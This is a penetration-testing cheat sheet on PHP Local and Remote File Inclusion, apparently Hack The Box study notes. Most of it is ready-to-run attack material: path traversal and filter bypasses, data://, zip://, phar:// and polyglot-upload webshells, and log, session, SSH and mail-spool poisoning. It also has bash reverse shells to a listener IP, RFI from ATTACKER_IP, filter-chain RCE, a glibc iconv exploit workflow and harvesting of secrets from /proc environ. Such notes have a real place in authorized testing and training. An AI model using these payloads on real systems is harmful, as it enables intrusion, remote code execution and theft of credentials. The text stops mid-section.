# File Inclusion

#LFI #RFI #FileInclusion #RemoteFileInclusion #LocalFileInclusion #PathTraversal #RCE #LogPoisoning #MailSpool #PHPWrappers #FilterChain #ffuf #wfuzz #BurpSuite

## What is this?

Web app dynamically includes files based on user input. LFI = local files, RFI = remote files (needs `allow_url_include=On`). Path traversal with `../../../` to read arbitrary files, potential RCE via log poisoning, file uploads, or PHP wrappers.

**Vulnerable code:** `include($_GET['page'] . '.php');`

**Resource:** [Barb'hack 2022: PHP LFI to RCE](https://www.riskinsight-wavestone.com/en/2022/09/barbhack-2022-leveraging-php-local-file-inclusion-to-achieve-universal-rce/)

---

## Tools

| Tool | Purpose |
|---|---|
| [[Tools/Scanning/ffuf\|ffuf]] / [[Tools/Scanning/wfuzz\|wfuzz]] | Fuzz for LFI parameters and path traversal variations |
| [[Tools/Web/Burpsuite\|Burp Suite]] | Manual interception and testing of file inclusion params |
| [[Tools/Web/LFI Suite\|LFI Suite]] | Automated LFI exploitation and path traversal |
| [[Tools/Web/php_filter_chain_generator\|php_filter_chain_generator]] | Generate PHP filter chains for LFI → RCE |
| [php_filter_chains_oracle_exploit](https://github.com/synacktiv/php_filter_chains_oracle_exploit) | Blind file **read** via filter-chain error oracle (no output reflected) |
| [[Tools/Web/fimap\|fimap]] | LFI/RFI scanner and exploitation tool |
| [[Tools/Web/LFI Freak\|LFI Freak]] / [[Tools/Web/liffy\|liffy]] | Alternative LFI exploitation frameworks |
| [cnext-exploits](https://github.com/ambionics/cnext-exploits) | CVE-2024-2961 PoC — read-only LFI → RCE |

---

## LFI Attack Types

### Basic LFI - Absolute Paths

```bash
# Linux
?file=/etc/passwd
?file=/var/log/apache2/access.log
?file=/proc/self/environ

# Windows  
?file=C:\Windows\win.ini                       # boot.ini only exists on XP/2003 — win.ini is the modern canary
?file=C:\Windows\System32\drivers\etc\hosts
?file=C:\inetpub\wwwroot\web.config
```

### Path Traversal - Relative Paths

```bash
?file=../../../etc/passwd
?file=..\..\..\..\windows\win.ini
?file=....//....//....//etc/passwd
```

### Filename Prefix/Append Bypass

App prepends/appends strings: `include('lang/' . $_GET['file'] . '.php')`

```bash
?file=../../../etc/passwd%00           # Null byte (PHP < 5.3.4)
?file=../../../etc/passwd/./././[...]  # Path truncation (4096-byte path limit, PHP < 5.3)
```

### Second-Order LFI

A value you control is **stored**, and a *different* feature later builds a file path from it — so the traversal fires in code you never sent it to directly.
- Register the username `../../../etc/passwd`; a later "download my avatar" endpoint builds `/profiles/<username>/avatar.png` and reads it.
- Upload a file whose stored **name** is `../../x` and trigger a feature that opens it by name.
- Test every field that is later used as a filename (username, uploaded filename, "export" names), not only parameters that look like paths.

---

## Filter Bypasses

### Non-Recursive Filters

Strips `../` once:

```bash
?file=....//....//....//etc/passwd       # Double slashes
?file=..././..././..././etc/passwd       # Mixed
?file=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd    # URL encode
?file=%252e%252e%252f%252e%252e%252f     # Double encode
```

### Windows Backslash Encoding

Windows accepts both `/` and `\` as path separators. Filters often only check forward slashes.

```bash
# Backslash traversal
?file=..\..\..\..\windows\win.ini

# URL-encoded backslash (%5c)
?file=..%5c..%5c..%5c..%5cwindows%5cwin.ini

# Double-encoded backslash (%255c)
?file=..%255c..%255c..%255c..%255cwindows%5cwin.ini

# Mix forward and backslashes to confuse filters
?file=../..\..\../windows/win.ini
?file=..%5c..%2f..%5c..%2fwindows%5cwin.ini
```

### Approved Path Bypass

Start with approved path then traverse:

```bash
?file=./images/../../../../../etc/passwd
?file=/var/www/html/../../../etc/passwd
```

### Extension Appending Bypass

```bash
# Null byte (PHP < 5.3.4)
?file=../../../etc/passwd%00
?file=../../../etc/passwd%00.jpg

# Path truncation (max path length)
?file=../../../etc/passwd/./././././[REPEAT 2048 TIMES]
```

### Real HTB Examples

```bash
# Basic traversal
?language=languages/../../../../../flag.txt

# URL encoded
?language=languages%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fflag.txt

# Approved path bypass
?language=./languages/../../../../../flag.txt

# Double encoded
?language=%25%32%65%25%32%65%25%32%66flag.txt

# Mixed slashes
?language=..//..//..//..//flag.txt

# Null byte + extension
?language=./languages/../../flag.txt%00.php
```

### Decode-order / parser differential — *why* double-encoding works

Double-encoding isn't a magic string; it exploits a **decode-order gap**. The filter and the sink run at *different decode stages*:

1. `.%252e%252f` arrives on the wire → the web server does the standard **one** URL-decode → `.%2e%2f`.
2. The app's filter inspects **that** string. No literal `../`, so it **passes**.
3. The app then calls `urldecode()` on the parameter itself — a **second** decode → `../` — and hands it to the sink.

> [!tip] **The vuln is not "there is no filter" — it's "the filter runs at a different decode stage than the sink."** Any input transformation applied *after* validation reopens whatever the validation closed. This is the same root cause as a command-injection double-parse (see [[Class notes/HTB Academy/CPTS v2 (claude)/Command Injection|Command Injection]] → *Re-parsed shell string*): data validated in one representation, then interpreted in another.

**Filename denylists sit at the same stage — encode a byte of the *filename*, not just the separators.** A separate keyword denylist (`etc/passwd` blocked, `etc/hosts` allowed) also runs pre-decode. Double-encode any byte inside the filename and the denylist goes blind:

```bash
# %2577 -> %77 after the wire decode (filter never sees "passwd") -> "w" after the app decode
?path=etc/pass%2577d           # 200, full /etc/passwd
```

**Generalised primitive:** double-encode *any* byte of the path — separator or filename. Encoding **every** byte is strictly safer than encoding only the separators, because it defeats filename-level denylisting too.

> [!warning] **Triage by response length, not status or MIME.** A file/image proxy (`img.php?path=`) often returns a fixed `Content-Type: image/png` regardless of what it actually read — raw bytes land in the body and nothing renders. Sort bulk output by **response length**; hits are trivially mistaken for misses on status/MIME alone.

> [!tip] **Once you have file read, stop fuzzing the filesystem — grep the retrieved source for the app's own URLs.** `grep -rhoE '[A-Za-z0-9_/.-]+\.php'` over recovered source names its own endpoints (including ones linked from nowhere in the UI, e.g. an `activate.php` referenced only in `register.php`). Brute force is the fallback, not the first move — and re-run the grep every time new source lands. Underscore-joined compounds like `swap_theme.php` never appear in `directory-list-2.3-medium`, so a "clean" wordlist scan misses exactly what source would have handed you.

---

## PHP Wrappers & Filters

### php://filter - Read Source

Viewing PHP executes it. Use filters to read as base64.

```bash
# Read config.php as base64
?file=php://filter/read=convert.base64-encode/resource=config

# Real example
?language=php://filter/read=convert.base64-encode/resource=configure

# Grab php.ini
curl "http://target.com/?language=php://filter/read=convert.base64-encode/resource=../../../../etc/php/7.4/apache2/php.ini"

# Decode
echo "BASE64_OUTPUT" | base64 -d
```

**Docs:**  
- [PHP Filters](https://www.php.net/manual/en/filters.php)
- [String Filters](https://www.php.net/manual/en/filters.string.php)
- [Conversion Filters](https://www.php.net/manual/en/filters.convert.php)

### data:// - Inject Code

Requires `allow_url_include=On`

```bash
# Basic
?file=data://text/plain,<?php phpinfo(); ?>

# Base64 encoded
?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8+

# Webshell
curl -s 'http://target.com/?language=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8%2BCg%3D%3D&cmd=id'

# Create payload
echo '<?php system($_GET["cmd"]); ?>' | base64
```

### php://input - POST Payloads

Requires `allow_url_include=On`

```bash
# Send payload via POST
curl -X POST -d '<?php system($_GET["cmd"]); ?>' 'http://target.com/?language=php://input&cmd=id'

# Alternative
curl -s -X POST --data '<?php system("whoami"); ?>' 'http://target.com/?file=php://input'
```

### expect:// - Direct Commands

Rarely available, needs manual install

```bash
?file=expect://id
?file=expect://whoami

# Check if enabled
curl "http://target.com/?file=php://filter/read=convert.base64-encode/resource=/etc/php/php.ini" | base64 -d | grep expect
```

### ssh2.exec:// & ssh2.sftp:// — SSH stream wrappers (LFI + creds → RCE)

When the PHP **`ssh2` extension** is loaded, PHP can open an SSH connection *through a stream* — so an LFI becomes **command execution over SSH**, as long as you have SSH credentials. The chain that makes this worth knowing: you've recovered creds (reused from FTP / a DB config / a leaked file) but SSH is **firewalled from the outside** — the web server reaching `localhost:22` on your behalf is the only way to use them.

**Preconditions — check all three, in this order (stop if #1 fails):**

| Requirement | How to check via the LFI |
|---|---|
| `ssh2` extension loaded | read a `phpinfo()` (look for `SSH2 Support => enabled`), **or** base64-read `php.ini` and grep `ssh2`, **or** LFI-list `/etc/php/*/mods-available/` for `ssh2.ini`. **No ssh2 ⇒ this whole path is dead.** |
| Valid SSH credentials | you supply them in the URL (`user:pass`) — reuse creds from FTP/DB/config leaks |
| Sink type | `include()`/`require()` sink needs `allow_url_include=On`; a *read* sink (`file_get_contents`/`readfile`/`fopen`) only needs `allow_url_fopen` (on by default) |

**URL format** — the command is everything after the host/port:

```
ssh2.exec://<user>:<pass>@<host>:<port>/<command>
```

> [!warning] **Opening the stream IS the execution — the return value is a trap.** `ssh2.exec://` runs the command as a *side effect of opening the stream*. If the app `echo`s the opened handle you get `Resource id #5`, **not** the command's output — and you never need the output anyway. Two consequences that will burn you if you don't internalise them:
> - **A `Resource id #N` means the stream OPENED — i.e. the SSH connection succeeded and your creds authenticated.** It does **not** mean your command ran successfully. (Bad auth returns `false`; `echo false` prints *nothing*, so "empty after the wrapper echoes" = auth failed, "`Resource id #N`" = connected.) **Stream-open success and command success are different things — from here every failure looks identical to success.**
> - **If the app only echoes the handle, you never see command output.** (A sink that *reads* the stream — `file_get_contents()`, `readfile()` — does return the output.) When it's the handle, judge execution by an **out-of-band side effect** (a callback / DNS lookup), never by the page.

**The sink usually mangles your string — find its behaviour first.** These wrappers are reached through some app parameter, and the code around the sink almost always (a) **concatenates a fixed suffix** onto your input (`fopen($_GET['format'] . "files/backup.zip")`) and (b) **echoes what it's about to open** (`Opening: <string>`). That echo is your **oracle** — it shows the exact string handed to `fopen()`, so you can fix encoding/collision problems *before* caring whether anything executed.

**Staged procedure — change one thing per stage:**

```bash
# 0. Confirm the extension exists (no ssh2 => dead). Read php.ini or a phpinfo page:
curl -s "http://target/?file=php://filter/read=convert.base64-encode/resource=/etc/php/8.1/apache2/php.ini" | base64 -d | grep -i ssh2

# 1. REACH THE BRANCH. The wrapper is worthless if the request doesn't hit the sink.
#    Satisfy every gate the code demands — right vhost/path, exact param NAME, required
#    flags, session/authz — then send a value with NO :// and look for the app's echo:
curl -s -b 'PHPSESSID=<sess>' -G http://file.target/download.php \
  --data-urlencode 'id=54' --data-urlencode 'show=true' --data-urlencode 'format=x'
#    -> "Opening: files/backup.zip"  = you're in the branch (session/authz OK). Good.
#    -> the app's normal page instead = a gate failed; fix that before touching the payload.

# 2. READ THE ORACLE. Add :// so your value becomes the wrapper; see how the suffix collides:
#    --data-urlencode: write the wrapper in PLAINTEXT, let curl encode it ONCE.
curl -s -b 'PHPSESSID=<sess>' -G http://file.target/download.php \
  --data-urlencode 'id=54' --data-urlencode 'show=true' \
  --data-urlencode 'format=ssh2.exec://yuri:mustang@127.0.0.1:22/id'
#    Opening: ssh2.exec://yuri:mustang@127.0.0.1:22/idfiles/backup.zip
#    -> the suffix welded onto "id" => one token "idfiles/backup.zip" (a command that doesn't exist)

# 3. SOLVE THE COLLISION. The exec string goes to a shell, so end your command and let the
#    junk become a separate, harmless one: a ";" terminator (or "#" to comment out the tail).
#      .../id;            -> runs `id`, then `files/backup.zip` fails harmlessly
#    Confirm the ";" survived by re-reading the Opening: line.

# 4. PROVE EXECUTION out-of-band (you cannot see output). Callback to a listener you control:
python3 -m http.server 8001        # terminal 1
curl -s -b 'PHPSESSID=<sess>' -G http://file.target/download.php \
  --data-urlencode 'id=54' --data-urlencode 'show=true' \
  --data-urlencode 'format=ssh2.exec://yuri:mustang@127.0.0.1:22/curl 10.10.15.212:8001/pwned;'
#    A "GET /pwned" in terminal 1 = RCE proven. Nothing = the command didn't run.

# 5. SHELL — only now. base64 the payload so >, &, ', + never touch the URL parser:
echo -n 'bash -i >& /dev/tcp/10.10.15.212/9001 0>&1' | base64 -w0     # YmFzaCat...
nc -lvnp 9001                       # terminal 1
curl -s -b 'PHPSESSID=<sess>' -G http://file.target/download.php \
  --data-urlencode 'id=54' --data-urlencode 'show=true' \
  --data-urlencode 'format=ssh2.exec://yuri:mustang@127.0.0.1:22/echo <BASE64>|base64 -d|bash;'
```

> [!warning] **Encode ONCE, at the outermost layer.** The classic failure: you hand-encode the command (`bash%20-c%20...`) *and* pass it through `--data-urlencode`, so `%` → `%25`, the server decodes that back to a literal `%`, and your spaces never materialise — the `Opening:` line shows `bash%20-c%20'...` as one giant token. With `--data-urlencode` you write **plaintext** and curl escapes it exactly once. (Same double-encode mechanic as the LFI decode-order gap above / the BroScience `%`-in-password trap — here it works *against* you.) Read it back off the `Opening:` oracle: real spaces = good, literal `%20` = you double-encoded.

> [!tip] **Why base64 the shell payload:** `>`, `&`, `'`, and especially `+` are fragile through URL parsing (`+` decodes to a space and silently corrupts the payload). `echo <b64>|base64 -d|bash` reduces the whole reverse shell to `[A-Za-z0-9+/=]`, and `--data-urlencode` escapes the one `+` to `%2B` correctly. Same reasoning as the quoting-layers problem in [[Class notes/HTB Academy/CPTS v2 (claude)/Command Injection|Command Injection]]: keep the fragile characters out of the transport.

> [!note] **Companion — `ssh2.sftp://` for arbitrary file read** over the same SSH session. You read as the *SSH user*, which usually sees more than `www-data` (e.g. that user's home, `user.txt`):
> ```
> ?file=ssh2.sftp://yuri:mustang@127.0.0.1:22/home/yuri/user.txt
> ```
> On some PHP builds the SFTP wrapper needs a doubled leading slash for an absolute path (`ssh2.sftp://…:22//etc/passwd`) — if a path returns empty, try adding one.

> [!warning] **Why it "fails" when it should work:** (1) the `ssh2` extension simply **isn't installed** on most hosts — verify before assuming creds are wrong; (2) an `include()` sink also needs `allow_url_include=On` — if nothing runs there, try the identical wrapper against a read-style sink; (3) you're not actually in the vulnerable branch (Stage 1) — a missing param/flag/session silently routes you elsewhere. Host-key verification is a non-issue against `127.0.0.1`.

### zip:// - Execute from Zips

```bash
# Create malicious zip
echo '<?php system($_GET["cmd"]); ?>' > shell.php
zip shell.jpg shell.php

# Upload then include
?file=zip://uploads/shell.jpg%23shell.php&cmd=id

# Full path often needed
?file=zip:///var/www/html/uploads/shell.jpg%23shell.php&cmd=whoami
```

### php://filter Chain RCE (No Write Required)

Chains multiple PHP filter conversions to generate arbitrary content from the empty string — achieves RCE via LFI with **no writable file, no upload, no `allow_url_include`**. Works on PHP 7.1+.

The encoding chain trick: stacking `convert.iconv.*` filters with `convert.base64-decode` causes the filter to construct arbitrary bytes, which PHP then executes when included.

```bash
# Install the generator
git clone https://github.com/synacktiv/php_filter_chain_generator
cd php_filter_chain_generator

# Generate a chain that executes a PHP payload
python3 php_filter_chain_generator.py --chain '<?php system($_GET["cmd"]); ?>'

# Output is a long php://filter/... URL — paste into the LFI parameter:
curl "http://target.com/?file=php://filter/convert.iconv.UTF8.CSISO2022KR|...[chain]...&cmd=id"

# One-liner: generate and trigger immediately
CHAIN=$(python3 php_filter_chain_generator.py --chain '<?php system($_GET["cmd"]); ?>' | tail -1)
curl -s "http://target.com/?file=${CHAIN}&cmd=id"

# For a reverse shell payload (URL-encode the shell command)
python3 php_filter_chain_generator.py --chain '<?php system($_GET["cmd"]); ?>'
# Then: ?file=<chain>&cmd=bash+-c+'bash+-i+>%26+/dev/tcp/10.10.14.5/9001+0>%261'
```

> [!tip]
> This is one of the most reliable LFI → RCE paths on HTB. If you have LFI on a PHP app and can't write files or poison logs, try filter chains first — they require only `include()` with a controllable parameter.

> [!warning] Filter chains need the sink to be `include()`/`require()`. If the parameter only *reads* (`file_get_contents`, `readfile`, `fopen`), the chain returns your payload as text and nothing executes — that's when you reach for CVE-2024-2961 below.

### CVE-2024-2961 — iconv/glibc Overflow (Read-Only LFI → RCE)

The one that turns a **file-read-only** LFI into RCE. `convert.iconv.UTF-8.ISO-2022-CN-EXT` triggers a one-byte out-of-bounds write in glibc's `iconv()`; the exploit leaks memory layout through the same LFI (`/proc/self/maps`, then the glibc binary itself), then corrupts PHP's `zend_mm_heap` so `custom_heap._free` points at `system`. No `include()`, no write primitive, no `allow_url_include`.

**Preconditions — check all four before burning time:**

| Requirement | How to check via the LFI |
|---|---|
| PHP 7.0.0 – 8.3.7 | `?file=/proc/self/cmdline`, or read `phpinfo` output |
| glibc ≤ 2.39 | read `/usr/lib/x86_64-linux-gnu/libc.so.6` version string, or `/etc/os-release` to infer |
| `convert.iconv`, `zlib.inflate`, `dechunk` filters available | attempt a plain `convert.base64-encode` filter first |
| `/proc/self/maps` readable | `?file=/proc/self/maps` returns the memory map |

```bash
# Confirm the vulnerable charset is reachable at all — a 500/blank where other
# filters return data is itself a strong signal the overflow fired
curl -s "http://<TARGET>/?file=php://filter/convert.iconv.UTF-8.ISO-2022-CN-EXT/resource=/etc/passwd"

# Confirm the leak primitive the exploit depends on
curl -s "http://<TARGET>/?file=/proc/self/maps" | head
```

```bash
# Exploitation — use the published PoC rather than hand-rolling the heap grooming
git clone https://github.com/ambionics/cnext-exploits
cd cnext-exploits
# The stock Remote class POSTs file=<path> to the URL (Remote.send: session.post(url, data={"file": path})).
# EDIT Remote.send()/download() to match YOUR sink (GET vs POST, param name, how the
# content comes back) before running — it's a template, not a turnkey scanner.
python3 cnext-exploit.py 'http://<TARGET>/index.php' 'id'
```

> [!note] Patched in glibc 2.40 (and backported by distros through 2024). A patched glibc on an otherwise ancient PHP kills this path entirely — check glibc, not PHP, first. Debian/Ubuntu security updates from ~May 2024 onward carry the fix.

> [!warning] The exploit corrupts the PHP heap. A failed attempt frequently segfaults the worker and can take the site down or leave it unstable — this is not a safe probe. Confirm the preconditions and get explicit sign-off before running it against anything you don't own.

### phar:// - PHP Archives

```bash
# Create phar (shell.php)
cat > shell.php << 'EOF'
<?php
$phar = new Phar('shell.phar');
$phar->startBuffering();
$phar->addFromString('shell.txt', '<?php system($_GET["cmd"]); ?>');
$phar->setStub('<?php __HALT_COMPILER(); ?>');
$phar->stopBuffering();
?>
EOF

# Compile and rename
php --define phar.readonly=0 shell.php
mv shell.phar shell.jpg

# Include
?file=phar://uploads/shell.jpg/shell.txt&cmd=id
```

---

## Remote File Inclusion (RFI)

Requires `allow_url_include=On` (disabled by default on modern PHP)

### Testing

```bash
# Local loopback (safer)
?file=http://127.0.0.1/index.php

# External test
?file=http://yourserver.com/test.txt

# Google test (usually blocked)
?file=http://google.com
```

### Basic RFI Shell

```bash
# On your server (shell.php)
<?php system($_GET['cmd']); ?>

# Start server
python3 -m http.server 8001

# Trigger
http://target.com/?language=http://ATTACKER_IP:8001/shell.php&cmd=id
```

### SMB-Based RFI (Windows)

```bash
# Start SMB server
impacket-smbserver -smb2support share $(pwd)

# UNC path inclusion
?file=\\ATTACKER_IP\share\shell.php&cmd=whoami
?file=//ATTACKER_IP/share/shell.php&cmd=whoami
```

> [!tip] On a **Windows** PHP host a UNC path is a *filesystem* path, not a URL wrapper, so it does **not** need `allow_url_include`. SMB is the RFI that still works when HTTP RFI is off. Outbound 445 is often blocked at the perimeter, but inside a lab or internal network it usually isn't.

### RFI Limitations

- Most modern servers disable `allow_url_include`
- Firewalls often block outbound HTTP
- WAFs detect external URLs
- When it works = instant RCE

---

## LFI + File Upload = RCE

Upload malicious file → Include with LFI → Code execution

### Image Files

```bash
# GIF magic bytes + payload
echo 'GIF89a<?php system($_GET["cmd"]); ?>' > shell.gif

# Upload then include
?file=./uploads/profile_images/shell.gif&cmd=id
```

### ZIP Upload

```bash
# Create webshell
echo '<?php system($_GET["cmd"]); ?>' > shell.php
zip shell.jpg shell.php

# Upload as "image" then include
?file=zip://./uploads/shell.jpg%23shell.php&cmd=whoami
```

### PHAR Upload

```bash
# See phar:// section above for creation
# Upload phar as .jpg/.png
?file=phar://./uploads/avatar.jpg/shell.txt&cmd=id
```

### Polyglot Files

```bash
# Valid image + PHP
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg

# Or append
echo '<?php system($_GET["cmd"]); ?>' >> legit_image.jpg

# Include
?file=./uploads/image.jpg&cmd=id
```

---

## Log Poisoning

Inject PHP into logs → Include log → Code execution

> [!note] Related payload class — **terminal escape injection**. The same log/header write primitives that let you inject PHP also let you plant **ANSI/OSC escape sequences** that attack whoever `cat`s the log later (an incident responder or admin): clipboard hijack, view spoofing, historically command injection. Different target (the *viewer's terminal*, not the web server), same injection point. See [[Tools/Command Shell/Terminator#Terminal Escape Sequence Injection — attacks on the emulator|Terminator → Terminal Escape Injection]].

### Apache/Nginx Logs

**Locations:**

```bash
# Linux
/var/log/apache2/access.log
/var/log/apache2/error.log
/var/log/nginx/access.log
/var/log/nginx/error.log

# Windows
C:\xampp\apache\logs\access.log
C:\xampp\apache\logs\error.log
```

**Attack:**

```bash
# 1. Read log
?file=../../../../var/log/apache2/access.log

# 2. Poison via User-Agent — SINGLE quotes inside the PHP (see warning below)
curl -A "<?php system(\$_GET['cmd']); ?>" http://target.com/

# 3. Include and execute
?file=../../../../var/log/apache2/access.log&cmd=id
```

> [!warning] **Use single quotes inside a log payload; one bad request ruins the log.** Apache's `combined` format writes a `"` in the User-Agent as `\"`. So `$_GET["cmd"]` lands in the log as `$_GET[\"cmd\"]`, and PHP throws a **parse error** on it (both verified on Apache 2.4.68 / PHP 8). PHP parses the *whole* file, so that error kills every later include of the log until it rotates. Get the payload right the first time: single quotes, or `$_GET[0]` with no quotes at all.

> [!note] **Can the web user even read the log?** On Debian/Ubuntu/Kali `/var/log/apache2` is `root:adm 750`, so `www-data` usually **can't** read `access.log` (verified on Kali). Log poisoning lands on misconfigured hosts, XAMPP/Windows, containers that log to a world-readable path, or a process running as a more privileged user. RHEL-family path: `/var/log/httpd/access_log`. If the logs aren't readable, try `/proc/self/fd/N` (below).

**Other injection points:**

```bash
# Referer — logged by the default combined format
curl -e "<?php system('id'); ?>" http://target.com/
```

> [!note] The `Cookie` header is **not** written by Apache's default `combined`/`common` formats (verified), so a cookie payload only lands if the target uses a custom `LogFormat` with `%{Cookie}i`. The request line (URI) and `Referer` are always logged. The URI is URL-encoded in the log, though, so `Referer`/`User-Agent` are the clean injection points.

### PHP Sessions

**Locations:**

```bash
/var/lib/php/sessions/sess_[PHPSESSID]
/var/lib/php5/sessions/sess_[PHPSESSID]
C:\Windows\Temp\sess_[PHPSESSID]
```

**Attack:**

```bash
# 1. Get session ID
PHPSESSID=nhhv8i0o6ua4g88bkdl9u1fdsd

# 2. Poison session data — use whichever parameter the APP stores in $_SESSION
#    (read the session file first to see which of your values appear in it; on HTB it's ?language=)
?language=<?php system($_GET['cmd']); ?>

# 3. Include
?file=/var/lib/php/sessions/sess_nhhv8i0o6ua4g88bkdl9u1fdsd&cmd=id
```

### IIS Logs (Windows)

**Locations:**

```bash
C:\inetpub\logs\LogFiles\W3SVC1\       # Default IIS log dir
C:\Windows\System32\LogFiles\W3SVC1\    # IIS 6 and older
# Daily files: u_exYYMMDD.log (u_ = UTF-8 logging, the default since IIS 7.5); exYYMMDD.log on older/ANSI configs
```

**Attack:**

```bash
# 1. Read IIS log (need to guess/know the date-based filename)
?file=C:\inetpub\logs\LogFiles\W3SVC1\u_ex250223.log

# 2. Poison via User-Agent — NO SPACES: W3C logging writes spaces in the UA as "+",
#    and "<?php+system" is not a valid open tag. The short echo tag needs no space:
curl -A '<?=system($_GET[0])?>' http://target.com/

# 3. Include and execute
?file=C:\inetpub\logs\LogFiles\W3SVC1\u_ex250223.log&0=whoami
```

**Note:** IIS logs use W3C extended format by default, which logs User-Agent, URI stem and query string. Spaces become `+` in the UA field, so keep payloads space-free.

### /proc/self/fd/ Poisoning

When log files aren't world-readable, open file descriptors in `/proc/self/fd/` sometimes are. Apache/Nginx hold FDs to their own logs.

```bash
# 1. Poison via User-Agent (same as Apache log poisoning)
curl -A '<?php system($_GET["cmd"]); ?>' http://target.com/

# 2. Brute-force the file descriptor number (typically 1-20)
for i in $(seq 1 25); do
    curl -s "http://target.com/?file=/proc/self/fd/$i&cmd=id" | grep -v "failed"
done

# Or fuzz with ffuf
ffuf -w <(seq 1 25) -u 'http://target.com/?file=/proc/self/fd/FUZZ&cmd=id' -fw 1
```

### /proc/self/environ — Harvest secrets & (sometimes) RCE

`/proc/self/environ` holds the **environment of the web process**. Two independent wins from an LFI/arbitrary-read:

**A. Read → secret harvest → privesc/lateral.** Apps and their systemd units routinely pass secrets as env vars — DB creds, API keys, `SECRET_KEY`, cloud tokens, and the app's `HOME`/`PWD` (which leaks the deploy path so you can then read source). No shell needed; the file read *is* the loot.

```bash
# The web process's own environment
?file=/proc/self/environ
curl -s "http://target.com/?file=../../../../proc/self/environ" | tr '\0' '\n'

# Other processes too, if readable (a root cron/daemon may hold better secrets)
?file=/proc/1/environ
for p in $(seq 1 3000); do curl -s "http://t/?file=/proc/$p/environ"; done   # spray
```

> [!tip] `environ` is NUL-separated — pipe through `tr '\0' '\n'` to read it. Leaked `HOME=/home/web` / `PWD` tells you where the app lives → then read `app.py`, `config.py`, `.env`, `requirements.txt` via the same LFI. See [[Linux Priv Esc]] (Credential Hunting) for what to do with harvested creds.

**B. Poison → RCE (CGI/older stacks only).** On **PHP-CGI / mod_cgi** setups the request `User-Agent` lands in the process environment as `HTTP_USER_AGENT`; inject PHP in `User-Agent`, then include `/proc/self/environ` to execute it — same family as log poisoning.

```bash
curl -A '<?php system($_GET["cmd"]); ?>' "http://target.com/?file=/proc/self/environ&cmd=id"
```

> [!warning] The poisoning→RCE path is **unreliable on modern PHP-FPM / mod_php** — the request env isn't kept in the worker's `/proc/self/environ`, so it usually just leaks static startup env, not your `User-Agent`. Treat **B** as a legacy bonus; **A (reading for secrets)** is the reliable, always-worth-it move.

### SSH Logs

```bash
# Locations
/var/log/auth.log       # Debian/Ubuntu
/var/log/secure         # RedHat/CentOS

# Poison via username. A modern OpenSSH CLIENT refuses this on the command line
# ("remote username contains invalid characters", both user@host and -l; verified on 10.5).
# A quoted User in a config file is not checked the same way (verified):
printf 'Host t\n  HostName target.com\n  User "<?php system($_GET[0]); ?>"\n' > /tmp/sshcfg
ssh -F /tmp/sshcfg t                      # auth fails — the attempt is what gets logged
# (or send the username from paramiko, which does no such validation)

# Include
?file=/var/log/auth.log&0=whoami
```

> [!note] Two reasons this often has nothing to include. (1) `auth.log`/`secure` are readable only by root/`adm`. (2) **Debian 12+ no longer installs rsyslog by default**, so failed logins go only to the binary systemd journal and there is no `auth.log` at all.

### Mail Spool Poisoning (SMTP → LFI = RCE)

The strongest mail-based vector, and a common HTB foothold (*Trick*). When **port 25** is open, local MTAs (Postfix/Sendmail/exim) deliver mail addressed to a **local system user** into an mbox **spool file** — `/var/mail/<user>` or `/var/spool/mail/<user>` — writing the body **verbatim**. Send a message whose body is PHP, then include the spool file: the mail body executes. Unlike log poisoning, the body isn't mangled by log formatting, so it's clean and reliable when logs aren't readable.

```bash
# 1. Deliver PHP to michael's spool over raw SMTP.
#    The recipient is a LOCAL user (no domain) — that's why it lands in /var/mail/michael.
nc <target> 25
HELO x
MAIL FROM: a@b.c
RCPT TO: michael
DATA
<?php system($_GET['cmd']); ?>
.
QUIT

# 2. Include the spool file → the PHP in the mail body runs
?page=/var/mail/michael&cmd=id

# If '../' is stripped non-recursively (e.g. str_replace("../","",$page)), double it up:
?page=....//....//....//....//var/mail/michael&cmd=id
```

**Spool locations:** `/var/mail/<user>`, `/var/spool/mail/<user>`. Enumerate valid local users from `/etc/passwd` (via the LFI) or SMTP `VRFY`/`RCPT`.

> [!warning] Spool files are `0660 <user>:mail`. The include only works if the **web process runs as that user** or is in the `mail` group. On *Trick* the PHP-FPM pool ran as `michael`, which is exactly why his spool was includable. Mail a user the web process *is*, so check `/proc/self/status` (`Uid:`) via the LFI first.
Full SMTP side — netcat vs `swaks`, user enumeration: [[SMTP]].

### Mail Logs

Distinct from spool poisoning above — here you inject into the mail *log*, not a delivered message body.

```bash
/var/log/mail.log             # Linux — poison via a crafted MAIL FROM / HELO, then include (same perms caveat as auth.log)
C:\Windows\System32\LogFiles\SMTPSVC1\   # Windows IIS SMTP service logs (mailroot\Pickup is a drop folder, not a log)
```

---

## phpinfo() + LFI Race Condition (Insomnia Technique)

If `phpinfo()` is exposed, it leaks the temp path of uploaded files before PHP deletes them. Race the LFI to include the temp file → RCE without `allow_url_include`.

**Requirements:** LFI vuln + `phpinfo()` accessible (e.g. `?file=phpinfo.php` or direct URL)

```bash
# 1. Check if phpinfo leaks upload_tmp_dir and temp file on upload
curl -s http://target.com/phpinfo.php | grep -i "upload_tmp_dir\|_FILES"

# 2. Use the phpinfo LFI race PoC
# Download: https://github.com/roughiz/lfito_rce
python3 lfito_rce.py -a 1 -l "http://target.com/?file=" -i "http://target.com/phpinfo.php" --lhost 10.10.14.5 --lport 9001
#   -a 1 = phpinfo race (2 = controlled-log mode)   -i = phpinfo URL   --lhost/--lport REQUIRED (it delivers a reverse shell)

# Manual approach — send multipart upload + LFI simultaneously in a loop
# phpinfo() shows the temp filename (e.g. /tmp/phpXXXXXX) in the upload section
# Race condition: include /tmp/phpXXXXXX before PHP's cleanup runs
```

**Why it works:** PHP writes uploaded files to `/tmp/phpXXXXXX`, executes the request, then deletes the temp file. `phpinfo()` echoes `$_FILES` including the temp path — race the LFI against the same request window.

---

## pearcmd.php LFI → RCE (PHP Docker / pecl installs)

`pearcmd.php` ships with the official PHP Docker images (`/usr/local/lib/php/pearcmd.php`) and some pecl installs. If an LFI can include it **and `register_argc_argv` is On**, PHP builds `$_SERVER['argv']` from the **raw query string split on `+`**. PEAR then treats your URL as a command line, and its `config-create` command writes a file with content you choose.

```bash
# Precondition: register_argc_argv=On. The php.ini-production default is Off, but the official
# Docker images ship WITHOUT a php.ini, so PHP's built-in default (On) applies there.

# config-create <root-path> <file>: the root path ends up inside the written config file,
# so put the PHP in it. No spaces anywhere — "+" is the argv separator.
# Original research form (Phith0n), writing to /tmp then including it:
